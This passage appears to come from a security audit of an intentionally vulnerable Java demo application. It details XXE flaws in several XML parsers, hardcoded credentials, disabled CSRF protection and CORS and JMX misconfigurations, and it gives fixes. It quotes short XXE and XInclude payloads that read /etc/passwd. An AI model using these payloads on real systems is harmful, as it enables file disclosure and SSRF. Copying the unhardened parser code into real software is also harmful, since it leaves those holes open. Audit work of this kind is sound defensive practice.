- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: Default `DocumentBuilderFactory` resolves external entities, and the resolved entity content is written into the HTTP response via `getTextContent()`. An attacker sends `<?xml version="1.0"?><!ENTITY xxe SYSTEM "file:///etc/passwd"><root>&xxe;</root>` and receives the file contents directly — fully in-band XXE file disclosure.

### [HIGH] XXE via XInclude in DocumentBuilder/xinclude/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-304`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled with no other hardening; an attacker can use `<xi:include href="file:///etc/passwd" parse="text"/>` to include local file contents (resolved by the parser, exfiltratable OOB; DTD-based XXE also works since features are default).

### [HIGH] XML External Entity injection in XMLReader/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: Features not hardened on the `XMLReader`; attacker-controlled XML resolves external entities → file read/SSRF.

### [HIGH] XML External Entity injection in DocumentHelper/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:391-392`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: dom4j `DocumentHelper.parseText` is XXE-prone on dom4j < 2.1.1 (as the code comment acknowledges); attacker XML with ENTITY declarations reads local files / SSRF.

### [HIGH] XXE via CVE-2018-1259 (Spring Data Commons / xmlbeam) in xmlbeam/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-437`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
...
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: `@ProjectedPayload` binding causes xmlbeam to parse the request body as XML with a non-hardened parser (CVE-2018-1259, fixed in Spring Data Commons 1.13.12/2.0.7 and xmlbeam 1.4.15). Attacker sends an XML payload with an external entity in `//userName`, whose resolved value is reflected back in `"hello, %s!"` — direct in-band XXE file disclosure.

### [MEDIUM] Sensitive information returned in error response in DocumentBuilder/vuln
- **File**: `src/main/java/org/joychou/controller/XXE.java:256-259`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
    e.printStackTrace();
    logger.error(e.toString());
    return e.toString();
}
```
- **Explanation**: Raw exception text (including parser/file paths, internal details, and possibly entity-resolution error messages useful for blind XXE exfiltration) is returned directly to the client.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via malicious xlsx upload parsed by Apache POI
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled xlsx file and parses it with POI's XSSFWorkbook. On POI ≤ 3.14, the embedded OOXML parts (e.g. `[Content_Types].xml`) are parsed by an XML parser that does not disable external entities, so an attacker can embed an external entity (e.g. `file:///etc/passwd` or an HTTP URL) in the package XML to exfiltrate local files or perform SSRF. The class comment itself confirms POI < 3.15 is XXE-vulnerable; fix by upgrading poi-ooxml to ≥ 3.15 (or disabling external entity resolution on the parser).

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) via xlsx-streamer parsing of user-uploaded file
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint accepts an attacker-controlled `.xlsx` upload and passes it directly to `StreamingReader.builder().open()`. XLSX files are ZIP archives containing XML; xlsx-streamer versions below 2.1.0 parse the internal XML (e.g., `xl/workbook.xml`) without disabling external entity resolution. An attacker crafts an xlsx whose embedded XML contains an external entity (e.g., pointing to `file:///etc/passwd` or an internal HTTP URL) and uploads it. The parser resolves the entity, enabling local file read, SSRF against internal services, or (on some parsers) denial of service via entity expansion ("billion laughs"). Impact: disclosure of sensitive server files and internal network requests. Fix: upgrade xlsx-streamer to 2.1.0+, which hardens XML parsing, and/or validate/sanitize uploaded files.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials in source code
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and plaintext passwords (`joychou123`, `admin123`) are hardcoded in source. Anyone with access to the repository/compiled artifact gains valid credentials, and the `admin` account holds the ADMIN role. Additionally, passwords are stored without any `PasswordEncoder`, so no hashing is applied. Credentials should be externalized to a secrets store and encoded with `BCryptPasswordEncoder` (or similar).

### [MEDIUM] CSRF protection disabled by default via configuration flag
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32,53-55`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: CSRF validation for the entire application is gated behind a single boolean property whose field default is `false`. If the property is missing/misconfigured (or the default survives injection in any context), the `RequestMatcher` returns `false` for every request and Spring Security performs no CSRF verification at all, allowing attacker sites to forge state-changing POST requests against authenticated users' sessions. Protection should be enabled by default (fail-closed), not disabled by a switch.

### [LOW] Misconfigured CORS allowed origin (scheme-less value)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942 (Permissive Cross-origin Policy)
- **Evidence**:
```java
allowOrigins.add("joychou.org");
```
- **Explanation**: An allowed origin must be a full origin (`scheme://host`); `"joychou.org"` is not a valid origin. Depending on the Spring Security version this is silently treated as a non-matching pattern or, when combined with `setAllowCredentials(true)` (line 102), such broad/incorrect origin entries risk either breaking the whitelist or, if later "fixed" to a wildcard-plus-credentials pattern by a developer, reflecting arbitrary origins with credentials allowed. Origins should be specified as `https://joychou.org` etc., and `allowCredentials(true)` should only be paired with an exact origin whitelist.

## src/main/resources/logback-online.xml

### [LOW] JMX configurator exposes logback management interface
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-486
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers the logback configuration as an MBean in the platform MBean server, allowing anyone with JMX access (e.g., via a remote JMX connector if enabled, or a compromised local agent) to read logs, change log levels, or reload/overwrite the configuration at runtime. If the JVM is started with JMX remote monitoring enabled (`com.sun.management.jmxremote.*`) without authentication/SSL, an unauthenticated attacker can modify the logging configuration or abuse the config-reload capability (in older logback versions, JMXConfigurator's reload-by-URL behavior could be abused to load attacker-influenced configuration). Unless JMX management of logback is explicitly required and the JMX endpoint is properly authenticated, this should be removed.
